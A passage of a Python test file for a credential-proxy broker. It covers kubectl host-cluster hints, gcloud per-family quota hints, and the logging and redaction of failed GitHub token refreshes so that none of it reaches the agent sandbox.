        return credential_proxy.KUBECTL_HOST_HINT_PREFIX + credential_proxy.KUBECTL_HOST_HINT_NAMED.format(
            cluster=cluster
        )

    def test_a_contextless_get_that_is_not_found_names_the_host_cluster(self):
        executor = self.executor(stderr=_KUBECTL_NOT_FOUND_STDERR, exit_code=1)

        result = executor.execute(["kubectl", "get", "namespace", "seeded-reliability"])

        self.assertIn(self.HOST, result.stderr)
        self.assertIn("--context <name>", result.stderr)
        self.assertEqual(1, result.exit_code)
        self.assertEqual("", result.stdout)
        self.assertEqual(
            f"{_KUBECTL_NOT_FOUND_STDERR}\n{self.hint_named(self.HOST)}\n", result.stderr
        )

    def test_a_contextless_list_with_no_resources_gets_the_line(self):
        executor = self.executor(stderr=_KUBECTL_NO_RESOURCES_STDERR + "\n")

        result = executor.execute(["kubectl", "get", "pods", "-n", "seeded-reliability"])

        self.assertIn(self.HOST, result.stderr)
        self.assertEqual(0, result.exit_code)
        self.assertEqual("", result.stdout)
        self.assertTrue(result.stderr.startswith(_KUBECTL_NO_RESOURCES_STDERR + "\n"))
        self.assertTrue(result.stderr.endswith(self.hint_named(self.HOST) + "\n"))

    def test_a_contextless_empty_json_list_keeps_its_stdout_and_gets_the_line(self):
        executor = self.executor(stdout=_KUBECTL_EMPTY_JSON_LIST)

        result = executor.execute(["kubectl", "get", "pdb", "-A", "-o", "json"])

        self.assertIn(self.HOST, result.stderr)
        self.assertEqual(0, result.exit_code)
        self.assertEqual(_KUBECTL_EMPTY_JSON_LIST, result.stdout)
        self.assertEqual(self.hint_named(self.HOST) + "\n", result.stderr)

    def test_a_contextless_read_that_found_something_is_unchanged(self):
        executor = self.executor(stdout=_KUBECTL_FOUND_STDOUT, stderr="Warning: something\n")

        result = executor.execute(["kubectl", "get", "pods", "-n", "seeded-reliability"])

        self.assertEqual(0, result.exit_code)
        self.assertEqual(_KUBECTL_FOUND_STDOUT, result.stdout)
        self.assertEqual("Warning: something\n", result.stderr)

    def test_a_non_empty_json_list_is_unchanged(self):
        listed = json.dumps({"kind": "List", "items": [{"kind": "Pod"}]})
        executor = self.executor(stdout=listed)

        result = executor.execute(["kubectl", "get", "pods", "-o", "json"])

        self.assertEqual(listed, result.stdout)
        self.assertEqual("", result.stderr)

    def test_a_read_with_context_that_is_not_found_is_unchanged(self):
        for argv in (
            ["kubectl", "--context", self.OTHER, "get", "namespace", "seeded-reliability"],
            ["kubectl", f"--context={self.OTHER}", "get", "namespace", "seeded-reliability"],
        ):
            with self.subTest(argv=argv):
                executor = self.executor(stderr=_KUBECTL_NOT_FOUND_STDERR, exit_code=1)
                result = executor.execute(argv)
                self.assertEqual(1, result.exit_code)
                self.assertEqual(_KUBECTL_NOT_FOUND_STDERR, result.stderr)

    def test_a_read_through_a_forwarded_kubeconfig_is_unchanged(self):
        # The shim sends KUBECONFIG (or the shell's pin, or a GKE `--context`)
        # as `kubeconfig_context`; that read named its cluster.
        executor = self.executor(stderr=_KUBECTL_NOT_FOUND_STDERR, exit_code=1)

        with mock.patch.object(executor, "_resolve_kubeconfig", return_value=None):
            result = executor.execute(
                ["kubectl", "get", "namespace", "seeded-reliability"], kubeconfig_context=self.OTHER
            )

        self.assertEqual(_KUBECTL_NOT_FOUND_STDERR, result.stderr)

    def test_other_empty_list_shapes_get_the_line(self):
        for stdout in (
            "apiVersion: v1\nitems: []\nkind: List\nmetadata:\n  resourceVersion: \"\"\n",
            "[]",
        ):
            with self.subTest(stdout=stdout):
                executor = self.executor(stdout=stdout)
                result = executor.execute(["kubectl", "get", "pods", "-o", "yaml"])
                self.assertEqual(stdout, result.stdout)
                self.assertEqual(self.hint_named(self.HOST) + "\n", result.stderr)

    def test_an_object_with_an_empty_items_field_is_not_an_empty_list(self):
        for stdout in (
            json.dumps({"kind": "Widget", "items": []}),
            "apiVersion: example.com/v1\nitems: []\nkind: Widget\n",
        ):
            with self.subTest(stdout=stdout):
                executor = self.executor(stdout=stdout)
                result = executor.execute(["kubectl", "get", "widget", "w", "-o", "yaml"])
                self.assertEqual("", result.stderr)

    def test_a_verb_that_is_not_a_lookup_is_unchanged(self):
        # api-resources and version print nothing about objects on a cluster.
        for argv in (
            ["kubectl", "api-resources", "--api-group=nope"],
            ["kubectl", "auth", "can-i", "get", "pods"],
        ):
            with self.subTest(argv=argv):
                executor = self.executor()
                result = executor.execute(argv)
                self.assertEqual("", result.stderr)

    def test_a_cut_or_timed_out_result_is_unchanged(self):
        executor = self.executor(stderr=_KUBECTL_NOT_FOUND_STDERR, exit_code=1)
        for field in ("truncated", "timed_out", "abandoned"):
            with self.subTest(field=field):
                came = credential_proxy.ExecutionResult(
                    exit_code=1, stdout="", stderr=_KUBECTL_NOT_FOUND_STDERR,
                    duration_ms=1, truncated=False, timed_out=False,
                )
                came = replace(came, **{field: True})
                self.assertIs(came, executor._with_host_hint(["kubectl", "get", "ns", "x"], came))

    def test_an_empty_context_value_names_no_cluster(self):
        # `--context "$CTX"` with CTX unset: kubectl reads current-context, the host.
        for argv in (
            ["kubectl", "--context=", "get", "namespace", "seeded-reliability"],
            ["kubectl", "--context", "", "get", "namespace", "seeded-reliability"],
        ):
            with self.subTest(argv=argv):
                executor = self.executor(stderr=_KUBECTL_NOT_FOUND_STDERR, exit_code=1)
                result = executor.execute(argv)
                self.assertIn(self.hint_named(self.HOST), result.stderr)
                self.assertEqual(1, result.exit_code)

    def test_a_found_object_whose_kind_ends_in_list_is_not_an_empty_answer(self):
        # A CRD kind like AllowList with a top-level `items` field of its own.
        for stdout in (
            json.dumps({"apiVersion": "example.com/v1", "kind": "AllowList", "items": []}),
            "apiVersion: example.com/v1\nitems: []\nkind: AllowList\n",
        ):
            with self.subTest(stdout=stdout):
                executor = self.executor(stdout=stdout)
                result = executor.execute(["kubectl", "get", "allowlist", "default-allow", "-o", "json"])
                self.assertEqual(stdout, result.stdout)
                self.assertEqual("", result.stderr)

    def test_a_header_only_custom_columns_read_gets_the_line(self):
        for flag in (
            ["-o", "custom-columns=NAME:.metadata.name"],
            ["-ocustom-columns=NAME:.metadata.name"],
            ["--output=custom-columns=NAME:.metadata.name"],
        ):
            with self.subTest(flag=flag):
                executor = self.executor(stdout="NAME\n")
                result = executor.execute(["kubectl", "get", "pods", "-n", "seeded-reliability", *flag])
                self.assertEqual("NAME\n", result.stdout)
                self.assertEqual(self.hint_named(self.HOST) + "\n", result.stderr)

    def test_a_custom_columns_read_with_rows_or_a_plain_one_line_read_is_unchanged(self):
        for argv, stdout in (
            (["kubectl", "get", "pods", "-o", "custom-columns=NAME:.metadata.name"], "NAME\ncheckout-0\n"),
            (["kubectl", "get", "pod", "checkout-0", "-o", "name"], "pod/checkout-0\n"),
        ):
            with self.subTest(argv=argv):
                executor = self.executor(stdout=stdout)
                result = executor.execute(argv)
                self.assertEqual("", result.stderr)

    def test_a_no_headers_custom_columns_read_with_one_row_is_unchanged(self):
        # --no-headers drops the header, so one line is a found row (lapis2002 on #3557).
        for no_headers in (["--no-headers"], ["--no-headers=true"]):
            with self.subTest(no_headers=no_headers):
                stdout = "v1.35.8-gke.1\n"
                executor = self.executor(stdout=stdout)
                result = executor.execute(
                    ["kubectl", "get", "node", "x", "-o", "custom-columns=V:.status.nodeInfo.kubeletVersion", *no_headers]
                )
                self.assertEqual(stdout, result.stdout)
                self.assertEqual("", result.stderr)

    def test_a_no_headers_false_custom_columns_read_still_reads_a_lone_header(self):
        executor = self.executor(stdout="NAME\n")
        result = executor.execute(
            ["kubectl", "get", "pods", "-o", "custom-columns=NAME:.metadata.name", "--no-headers=false"]
        )
        self.assertEqual(self.hint_named(self.HOST) + "\n", result.stderr)

    def test_a_failure_that_is_not_not_found_is_unchanged(self):
        stderr = 'error: the server doesn\'t have a resource type "pdbx"'
        executor = self.executor(stderr=stderr, exit_code=1)

        result = executor.execute(["kubectl", "get", "pdbx"])

        self.assertEqual(stderr, result.stderr)

    def test_without_a_host_name_the_line_still_says_where_it_read(self):
        executor = self.executor(stderr=_KUBECTL_NOT_FOUND_STDERR, exit_code=1)
        executor.host_context = ""

        result = executor.execute(["kubectl", "describe", "namespace", "seeded-reliability"])

        self.assertIn(
            credential_proxy.KUBECTL_HOST_HINT_PREFIX + credential_proxy.KUBECTL_HOST_HINT_UNNAMED,
            result.stderr,
        )

    def test_the_line_is_never_read_as_a_refusal_or_a_halt(self):
        import importlib.util

        spec = importlib.util.spec_from_file_location("permission_refusal_stop", _REFUSAL_STOP_PATH)
        stop = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(stop)
        command = {"command": "kubectl get namespace seeded-reliability"}
        for hint in (self.hint_named(self.HOST), credential_proxy.KUBECTL_HOST_HINT_PREFIX
                     + credential_proxy.KUBECTL_HOST_HINT_UNNAMED):
            for text in (hint, f"{_KUBECTL_NOT_FOUND_STDERR}\n{hint}\n",
                         json.dumps({"output": f"{_KUBECTL_NOT_FOUND_STDERR}\n{hint}\n", "exit_code": 1})):
                with self.subTest(text=text):
                    for failed in (True, False):
                        self.assertIsNone(stop.classify_refusal(command, text, failed=failed))
                    self.assertIsNone(stop.definitive_block(text))
                    for pattern in (stop._POLICY_ACTION_RE, stop._RULE_LINE_RE, stop._VERB_LINE_RE,
                                    stop._RENDER_LINE_RE, stop._API_DENIED_RE):
                        self.assertIsNone(pattern.search(text), pattern.pattern)
            # Nor in the proxy's own refusal vocabulary.
            for word in ("refus", "denied", "forbidden", "not permitted", "blocked"):
                self.assertNotIn(word, hint.lower())


class GcloudRegionQuotaHintTest(unittest.TestCase):
    """A successful `regions describe` names the per-family quota read it lacks (#7886)."""

    QUOTAS_JSON = '{"quotas": [{"limit": 24.0, "metric": "CPUS", "usage": 8.0}]}\n'
    DESCRIBE = ["gcloud", "compute", "regions", "describe", "us-central1", "--project=demo-project",
                "--format=json(quotas)"]

    def setUp(self):
        temp_dir = tempfile.TemporaryDirectory()
        self.addCleanup(temp_dir.cleanup)
        self.temp_dir = Path(temp_dir.name)

    def executor(self, stdout="", stderr="", exit_code=0):
        """An executor whose gcloud prints `stdout`/`stderr` and exits `exit_code`."""
        executor = CommandExecutor(
            timeout_seconds=5,
            max_output_bytes=4096,
            state_dir=str(self.temp_dir / "state"),
            scoped_pool=None,
        )
        stub_dir = self.temp_dir / "bin"
        stub_dir.mkdir(exist_ok=True)
        (stub_dir / "stdout").write_text(stdout, encoding="utf-8")
        (stub_dir / "stderr").write_text(stderr, encoding="utf-8")
        stub = stub_dir / "gcloud"
        stub.write_text(
            f'#!/bin/bash\ncat "{stub_dir}/stdout"\ncat "{stub_dir}/stderr" >&2\nexit {exit_code}\n',
            encoding="utf-8",
        )
        stub.chmod(0o755)
        executor.executables["gcloud"] = str(stub)
        return executor

    def hint(self, project="demo-project", region="us-central1"):
        return credential_proxy.KUBECTL_HOST_HINT_PREFIX + credential_proxy.GCLOUD_REGION_QUOTA_HINT.format(
            project=project, region=region
        )

    def suggested_command(self, hint):
        return hint.rsplit(": ", 1)[1]

    def test_a_describe_that_printed_its_quotas_gets_the_read_filled_in(self):
        executor = self.executor(stdout=self.QUOTAS_JSON)

        result = executor.execute(list(self.DESCRIBE))

        self.assertEqual(0, result.exit_code)
        self.assertEqual(self.QUOTAS_JSON, result.stdout)
        self.assertEqual(self.hint() + "\n", result.stderr)
        self.assertIn("--consumer=projects/demo-project", result.stderr)
        self.assertIn("dimensions.region=us-central1", result.stderr)
        self.assertIn("compute.googleapis.com/cpus_per_vm_family", result.stderr)
        self.assertIn("no usage", result.stderr)
        self.assertEqual(1, result.stderr.count("\n"))

    def test_existing_stderr_is_kept_ahead_of_the_line(self):
        executor = self.executor(stdout=self.QUOTAS_JSON, stderr="WARNING: something")

        result = executor.execute(list(self.DESCRIBE))

        self.assertEqual(f"WARNING: something\n{self.hint()}\n", result.stderr)
        self.assertEqual(self.QUOTAS_JSON, result.stdout)

    def test_other_spellings_of_the_describe_get_the_line(self):
        for argv, project, region in (
            (["gcloud", "compute", "regions", "describe", "europe-west4", "--project", "other-project"],
             "other-project", "europe-west4"),
            (["gcloud", "--project=demo-project", "beta", "compute", "regions", "describe", "us-east4"],
             "demo-project", "us-east4"),
            # No --project: gcloud's default project, which the broker does not name.
            (["gcloud", "compute", "regions", "describe", "us-central1"], "<project>", "us-central1"),
        ):
            with self.subTest(argv=argv):
                executor = self.executor(stdout="quotas:\n- limit: 24.0\n  metric: CPUS\n")
                result = executor.execute(argv)
                self.assertEqual(self.hint(project=project, region=region) + "\n", result.stderr)

    def test_a_value_that_is_not_a_plain_id_keeps_its_placeholder(self):
        executor = self.executor(stdout=self.QUOTAS_JSON)

        result = executor.execute(
            ["gcloud", "compute", "regions", "describe", "US_CENTRAL", "--project=example.com:proj"]
        )

        self.assertEqual(self.hint(project="<project>", region="<region>") + "\n", result.stderr)

    def test_a_failed_describe_is_unchanged(self):
        stderr = "ERROR: (gcloud.compute.regions.describe) Could not fetch resource:\n - Unknown region.\n"
        executor = self.executor(stdout='{"quotas": []}', stderr=stderr, exit_code=1)

        result = executor.execute(list(self.DESCRIBE))

        self.assertEqual(1, result.exit_code)
        self.assertEqual(stderr, result.stderr)

    def test_a_describe_with_no_quotas_list_is_unchanged(self):
        # Collectors read these as failed reads and quote stderr as the reason.
        for stdout in (
            '{"quotas": null}\n',
            '{"quotas": {"metric": "CPUS"}}\n',
            "quotas: not-a-list\n",
            '{"quotas": [\n',
            "garbage quotas ][ {\n",
            "[]\n",
        ):
            with self.subTest(stdout=stdout):
                executor = self.executor(stdout=stdout)
                result = executor.execute(list(self.DESCRIBE))
                self.assertEqual(stdout, result.stdout)
                self.assertEqual("", result.stderr)

    def test_a_describe_that_lists_an_n4_or_c4_row_is_unchanged(self):
        for metric in ("N4_CPUS", "C4_CPUS"):
            with self.subTest(metric=metric):
                stdout = json.dumps({"quotas": [{"limit": 24.0, "metric": metric, "usage": 0.0}]})
                executor = self.executor(stdout=stdout)
                result = executor.execute(list(self.DESCRIBE))
                self.assertEqual(stdout, result.stdout)
                self.assertEqual("", result.stderr)

    def test_a_prefixed_or_mentioned_family_metric_still_gets_the_line(self):
        """Only an exact N4_CPUS or C4_CPUS row suppresses the line: a
        committed-use metric or a free-text mention is not one."""
        for quotas in (
            [{"limit": 24.0, "metric": "COMMITTED_N4_CPUS", "usage": 0.0}],
            [{"limit": 24.0, "metric": "COMMITTED_C4_CPUS", "usage": 0.0}],
            [{"limit": 24.0, "metric": "CPUS", "usage": 0.0, "description": "not N4_CPUS"}],
        ):
            with self.subTest(quotas=quotas):
                stdout = json.dumps({"quotas": quotas})
                result = self.executor(stdout=stdout).execute(list(self.DESCRIBE))
                self.assertEqual(stdout, result.stdout)
                self.assertIn("per-family CPU quota", result.stderr)

    def test_the_line_says_how_to_read_the_value(self):
        hint = self.hint()
        self.assertIn("-1 is unlimited", hint)
        self.assertIn("an empty value is unconfirmed (it may be 0), not open", hint)

    def test_a_describe_without_quotas_in_its_output_is_unchanged(self):
        executor = self.executor(stdout='{"name": "us-central1"}\n')

        result = executor.execute(
            ["gcloud", "compute", "regions", "describe", "us-central1", "--format=json(name)"]
        )

        self.assertEqual("", result.stderr)

    def test_other_gcloud_commands_are_unchanged(self):
        for argv in (
            ["gcloud", "compute", "regions", "list", "--format=json(name,quotas)"],
            ["gcloud", "compute", "project-info", "describe", "--format=json(quotas)"],
            ["gcloud", "compute", "zones", "describe", "us-central1-a"],
        ):
            with self.subTest(argv=argv):
                executor = self.executor(stdout=self.QUOTAS_JSON)
                result = executor.execute(argv)
                self.assertEqual(self.QUOTAS_JSON, result.stdout)
                self.assertEqual("", result.stderr)

    def test_a_profile_callers_confined_describe_is_unchanged(self):
        # The confined run (_execute_confined) adds no hint line, so the broker
        # never points a profile worker at the quota read.
        import task_confinement

        target = credential_proxy_client.ClusterTarget(
            project="demo-project", location="us-central1", cluster="cluster-a"
        )
        confined = task_confinement.confine(
            ["gcloud", "compute", "regions", "describe", "us-central1", "--format=json(quotas)"], None, target
        )
        executor = self.executor(stdout=self.QUOTAS_JSON)

        result = executor.execute(confined.argv, confined=confined)

        self.assertEqual(self.QUOTAS_JSON, result.stdout)
        self.assertEqual("", result.stderr)

    def test_a_cut_or_timed_out_result_is_unchanged(self):
        for field in ("truncated", "timed_out", "abandoned"):
            with self.subTest(field=field):
                came = credential_proxy.ExecutionResult(
                    exit_code=0, stdout=self.QUOTAS_JSON, stderr="",
                    duration_ms=1, truncated=False, timed_out=False,
                )
                came = replace(came, **{field: True})
                self.assertIs(came, credential_proxy._with_region_quota_hint(list(self.DESCRIBE), came))

    def test_an_output_cut_by_the_cap_gets_no_line(self):
        # The executor's own cap, end to end: quotas on stdout, but cut.
        stdout = '{"quotas": [' + ", ".join(['{"limit": 1.0, "metric": "CPUS"}'] * 400) + "]}"
        executor = self.executor(stdout=stdout)

        result = executor.execute(list(self.DESCRIBE))

        self.assertTrue(result.truncated)
        self.assertNotIn(credential_proxy.GCLOUD_REGION_QUOTA_HINT.split(" (")[0], result.stderr)

    def test_the_suggested_read_passes_command_policy(self):
        import command_policy

        for project, region in (("demo-project", "us-central1"), ("<project>", "<region>")):
            command = self.suggested_command(self.hint(project=project, region=region))
            for family in ("N4", "C4"):
                with self.subTest(project=project, family=family):
                    argv = shlex.split(command.replace(credential_proxy.GCLOUD_FAMILY_QUOTA_PLACEHOLDER, family))
                    self.assertEqual(["gcloud", "alpha", "services", "quota", "list"], argv[:5])
                    decision = command_policy.evaluate(argv)
                    self.assertTrue(decision.allowed, (argv, decision))

    def test_the_suggested_read_is_one_command(self):
        command = self.suggested_command(self.hint())
        argv = shlex.split(command.replace(credential_proxy.GCLOUD_FAMILY_QUOTA_PLACEHOLDER, "N4"))
        for token in argv:
            self.assertNotIn(token, ("|", "||", "&&", ";", "&"))
        self.assertNotIn("\n", command)

    def test_the_suggested_read_matches_the_skill(self):
        # capacity-obtainability's "A. Quota Verification" documents the same read.
        skill = (
            Path(__file__).resolve().parent.parent / "skills" / "capacity-obtainability" / "SKILL.md"
        ).read_text(encoding="utf-8")
        documented = re.search(r"gcloud alpha services quota list[^`]*?effectiveLimit\)\"", skill, re.S)
        self.assertIsNotNone(documented)
        documented_argv = shlex.split(documented.group(0).replace("\\\n", " "))
        suggested_argv = shlex.split(
            self.suggested_command(self.hint(project="<project>", region="us-central1")).replace(
                credential_proxy.GCLOUD_FAMILY_QUOTA_PLACEHOLDER, "N4"
            )
        )
        self.assertEqual(documented_argv, suggested_argv)

    def test_the_suggested_read_matches_the_stockout_sop(self):
        # The SOP's Remediation Feasibility Gate carries the third copy, with
        # every value a placeholder.
        sop = (
            Path(__file__).resolve().parent.parent / "governance" / "stockout_prevention_sop.md"
        ).read_text(encoding="utf-8")
        documented = re.findall(r"`(gcloud alpha services quota list [^`]*)`", sop)
        self.assertEqual(1, len(documented), documented)
        self.assertEqual(
            shlex.split(documented[0]),
            shlex.split(self.suggested_command(self.hint(project="<project>", region="<region>"))),
        )

    def test_the_line_is_never_read_as_a_refusal_or_a_halt(self):
        import importlib.util

        spec = importlib.util.spec_from_file_location("permission_refusal_stop", _REFUSAL_STOP_PATH)
        stop = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(stop)
        command = {"command": shlex.join(self.DESCRIBE)}
        for hint in (self.hint(), self.hint(project="<project>", region="<region>")):
            for text in (hint, f"{self.QUOTAS_JSON}{hint}\n",
                         json.dumps({"output": f"{self.QUOTAS_JSON}{hint}\n", "exit_code": 0})):
                with self.subTest(text=text):
                    for failed in (True, False):
                        self.assertIsNone(stop.classify_refusal(command, text, failed=failed))
                    self.assertIsNone(stop.definitive_block(text))
                    for pattern in (stop._POLICY_ACTION_RE, stop._RULE_LINE_RE, stop._VERB_LINE_RE,
                                    stop._RENDER_LINE_RE, stop._API_DENIED_RE):
                        self.assertIsNone(pattern.search(text), pattern.pattern)
            # Nor in the proxy's own refusal vocabulary, nor the collectors'
            # truncation marker.
            for word in ("refus", "denied", "forbidden", "not permitted", "blocked", "truncated"):
                self.assertNotIn(word, hint.lower())


class ForgeRefreshExecutorTest(unittest.TestCase):
    """A failed refresh splits its diagnosis: detail to the log, none to the caller.

    The reply crosses back into the agent sandbox and the caller renders the
    resulting reason code into a chat room, so it stays output-free. The
    helper's stderr carries the broker's actual refusal and is the only thing
    an operator has to read, so it has to reach the sidecar's own log.

    The split lives on the executor rather than on the route because the route
    is not the only caller: a forge's credential strategy asks for the same
    operation in-process, and a diagnosis only the HTTP path logged would be
    absent for exactly the clone that failed.
    """

    def setUp(self):
        # Every mint names its repository as an entry registers it
        # (credential_proxy.minter_repository_name); nothing is registered here, so
        # each is named as it came.
        registered = mock.patch("gitops_workspace.registered_github_names", return_value={})
        registered.start()
        self.addCleanup(registered.stop)
        self.temp_dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp_dir.cleanup)
        helpers = Path(self.temp_dir.name)
        (helpers / "github_token_refresh.py").write_text("#!/usr/bin/env python3\n")
        patch = mock.patch.object(
            credential_proxy, "FORGE_REFRESH_HELPER_DIR", str(helpers)
        )
        patch.start()
        self.addCleanup(patch.stop)

    def _refresh(self, result, provider="github"):
        executor = credential_proxy.CommandExecutor.__new__(
            credential_proxy.CommandExecutor
        )
        executor.execute_internal = lambda argv: result
        # Reading the managed list needs the gitops-state ConfigMap. Answering
        # it here keeps these tests about what a failed refresh logs; the gate
        # itself is tested below.
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            with self.assertLogs(credential_proxy.LOGGER, level="WARNING") as logs:
                with self.assertRaises(RuntimeError) as raised:
                    executor.refresh_forge_credential(provider, "gke-agentic/infra")
        return str(raised.exception), logs.output

    @staticmethod
    def _failure(stderr):
        return credential_proxy.ExecutionResult(
            exit_code=1,
            stdout="",
            stderr=stderr,
            duration_ms=5,
            truncated=False,
            timed_out=False,
        )

    def test_logs_broker_refusal_but_keeps_it_out_of_what_it_raises(self):
        refusal = "Minty returned error (HTTP 403): installation not found"
        message, logs = self._refresh(self._failure(refusal + "\n"))

        self.assertIn(refusal, "\n".join(logs))
        self.assertEqual(message, "credential refresh failed")

    def test_truncates_oversized_stderr(self):
        # `_execute` bounds output at CREDENTIAL_PROXY_MAX_OUTPUT_BYTES, 4 MiB by
        # default, which is not a log line -- and this path runs on every failed
        # cron tick.
        # The tail: the helper names the failure on its last line, after the
        # steps that ran before it.
        _, logs = self._refresh(self._failure("x" * 5000 + "FATAL: why"))

        detail = logs[0].split("github credential refresh exited 1: ", 1)[1]
        self.assertEqual(1000, len(detail))
        self.assertTrue(detail.endswith("FATAL: why"))

    def test_omits_the_detail_when_stderr_is_empty(self):
        _, logs = self._refresh(self._failure("   \n"))

        self.assertTrue(logs[0].endswith("github credential refresh exited 1"))

    def _failed_refresh(self, exit_code, stderr="FATAL: why", timed_out=False):
        """The executor, what its refresh raised and the one record it logged, for a helper that ended with `exit_code`."""
        executor = credential_proxy.CommandExecutor.__new__(credential_proxy.CommandExecutor)
        executor.execute_internal = lambda argv: credential_proxy.ExecutionResult(
            exit_code=exit_code, stdout="", stderr=stderr, duration_ms=5, truncated=False, timed_out=timed_out
        )
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            with self.assertLogs(credential_proxy.LOGGER, level="WARNING") as logs:
                with self.assertRaises(Exception) as raised:
                    executor.refresh_forge_credential("github", "gke-agentic/infra")
        (record,) = logs.records
        return executor, raised.exception, record

    def test_each_exit_code_of_the_helper_gives_its_class_in_the_log_and_on_the_failure(self):
        for exit_code, failure_class in (
            (3, "no-identity"),
            (4, "minter-unreachable"),
            (5, "minter-refused"),
            # No entry: the helper's own 1, argparse's 2, a code no step has,
            # a kill by a signal as the executor returns it and as a shell does.
            (1, "unknown"),
            (2, "unknown"),
            (6, "unknown"),
            (-9, "unknown"),
            (137, "unknown"),
        ):
            with self.subTest(exit_code=exit_code):
                _, failure, record = self._failed_refresh(exit_code)
                line = json.loads(credential_proxy.JsonLineFormatter().format(record))
                # Another value: the operator reads the wrong step of the token path.
                self.assertEqual(failure_class, line["failure_class"])
                # Another text: hack/ci-env.sh and every reader that matches
                # "github <action> exited <n>: " lose the line.
                self.assertEqual(f"github credential refresh exited {exit_code}: FATAL: why", line["message"])
                # Not on the failure: a caller that `_refresh_under_lock` hands
                # the failure to has no class.
                self.assertEqual(failure_class, failure.failure_class)
                # Another type or text: both reach responses (the route's
                # fixed text, the type name `MintedWriteCredential` answers with).
                self.assertIs(RuntimeError, type(failure))
                self.assertEqual("credential refresh failed", str(failure))

    def test_the_refresh_asks_the_helper_for_its_class_exit_codes(self):
        # No flag: the helper ends each failure with 1, and each class reads
        # as unknown. The flag in another place: argparse takes it as the
        # repository of a mint.
        executor = credential_proxy.CommandExecutor.__new__(credential_proxy.CommandExecutor)
        calls = []
        executor.execute_internal = lambda argv: calls.append(argv) or credential_proxy.ExecutionResult(
            exit_code=0, stdout="", stderr="", duration_ms=5, truncated=False, timed_out=False
        )
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            executor.refresh_forge_credential("github", "gke-agentic/infra")

        ((helper, *arguments),) = calls
        self.assertTrue(helper.endswith("/github_token_refresh.py"), helper)
        self.assertEqual(["--class-exit-codes", "gke-agentic/infra"], arguments)

    def test_a_timeout_is_unknown_in_the_log_and_stays_a_timeout(self):
        _, failure, record = self._failed_refresh(124, stderr="", timed_out=True)

        self.assertEqual("unknown", record.audit["failure_class"])
        self.assertEqual("unknown", failure.failure_class)
        # Another type: `_refresh_under_lock` keeps a timeout in its failure memo.
        self.assertIs(TimeoutError, type(failure))
        self.assertEqual("credential refresh timed out", str(failure))

    def test_the_failure_memo_hands_on_the_class_with_the_failure(self):
        # A caller that queued before the failure gets the same failure, so the
        # same class, and the helper does not run for it.
        with mock.patch.object(credential_proxy.time, "monotonic", side_effect=[
            100.0, 100.0, 100.0, 100.0,  # the first caller: queued_at, lock-free now, now, failed_at
            50.0, 101.0,                 # the second, queued before the failure: queued_at, lock-free now
        ]):
            executor, failure, _ = self._failed_refresh(4)
            executor.execute_internal = lambda argv: self.fail("the helper ran for the queued caller")
            with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
                with self.assertRaises(RuntimeError) as handed_on:
                    executor.refresh_forge_credential("github", "gke-agentic/infra")

        self.assertIs(failure, handed_on.exception)
        self.assertEqual("minter-unreachable", handed_on.exception.failure_class)

    def test_the_route_answers_a_classed_failure_as_before_and_with_nothing_of_the_helper(self):
        # The helper's text and the class are for the broker's log. The
        # response crosses into the sandbox: it is the same object for every
        # class, and neither is in it.
        marker = "MARKER-IN-THE-HELPERS-STDERR"
        executor = credential_proxy.CommandExecutor.__new__(credential_proxy.CommandExecutor)
        executor.execute_internal = lambda argv: credential_proxy.ExecutionResult(
            exit_code=4, stdout=marker, stderr=f"FATAL: {marker}", duration_ms=5, truncated=False, timed_out=False
        )
        handler = CredentialProxyHandler.__new__(CredentialProxyHandler)
        handler.max_request_bytes = 65536
        encoded = json.dumps({"repository": "gke-agentic/infra"}).encode()
        handler.headers = {"Content-Length": str(len(encoded))}
        handler.rfile = io.BytesIO(encoded)
        handler.executor = executor
        replies = []
        handler._json = lambda status, payload: replies.append((status, payload))
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            with self.assertLogs(credential_proxy.LOGGER, level="WARNING") as logs:
                handler._handle_forge_refresh()

        logged = "\n".join(credential_proxy.JsonLineFormatter().format(record) for record in logs.records)
        # Absent: the one place that says why the mint failed is gone.
        self.assertIn(marker, logged)
        self.assertIn('"failure_class":"minter-unreachable"', logged)
        # Another object: an answer of the broker changed.
        self.assertEqual(
            [(HTTPStatus.BAD_GATEWAY, {"error": "credential refresh failed", "code": "FORGE_TOKEN_REFRESH_FAILED", "forge": "github"})],
            replies,
        )

    def test_a_successful_refresh_logs_what_the_helper_said_at_info(self):
        # The helper names the branch that minted the identity token and how
        # long it took; a refresh that fell through to gcloud and still
        # succeeded is visible only from this line.
        said = (
            "[SRE-AUTH] WARNING: no identity token from the metadata server (HTTP Error 404: Not Found after 0.01s); asking gcloud.\n"
            "[SRE-AUTH] Minted the broker OIDC token through gcloud in 1.20s.\n"
            "[SRE-AUTH] GitHub authentication successfully configured for repository: gke-agentic/infra\n"
        )
        executor = credential_proxy.CommandExecutor.__new__(credential_proxy.CommandExecutor)
        executor.execute_internal = lambda argv: credential_proxy.ExecutionResult(
            exit_code=0, stdout="", stderr=said, duration_ms=5, truncated=False, timed_out=False
        )
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            with self.assertLogs(credential_proxy.LOGGER, level="INFO") as logs:
                executor.refresh_forge_credential("github", "gke-agentic/infra")
        line = [entry for entry in logs.output if "github credential refresh: " in entry]
        self.assertEqual(1, len(line), logs.output)
        self.assertIn("asking gcloud", line[0])
        self.assertIn("through gcloud in 1.20s", line[0])
        self.assertTrue(line[0].startswith("INFO:"))

    def test_a_successful_read_only_mint_logs_nothing(self):
        # One per clone of a context repository; only the refresh asks for the
        # success line.
        executor = credential_proxy.CommandExecutor.__new__(credential_proxy.CommandExecutor)
        executor.execute_internal = lambda argv: credential_proxy.ExecutionResult(
            exit_code=0, stdout="ghs_token", stderr="[SRE-AUTH] Minted a read-only installation token for repository: o/r\n", duration_ms=5, truncated=False, timed_out=False
        )
        with self.assertNoLogs(credential_proxy.LOGGER, level="INFO"):
            executor._run_forge_helper("github", Path(__file__), ["o/r", "--read-only"], "read-only credential mint")

    def test_redacts_token_shapes_out_of_the_detail(self):
        token = "ghs_" + "A" * 36
        _, logs = self._refresh(self._failure(f"HTTP 403 echoed {token} back"))

        self.assertNotIn(token, logs[0])
        self.assertIn("[REDACTED]", logs[0])

    def test_redacts_before_truncating(self):
        # Truncating first would slice a token in half and leave the prefix in
        # the log, where the shape no longer matches.
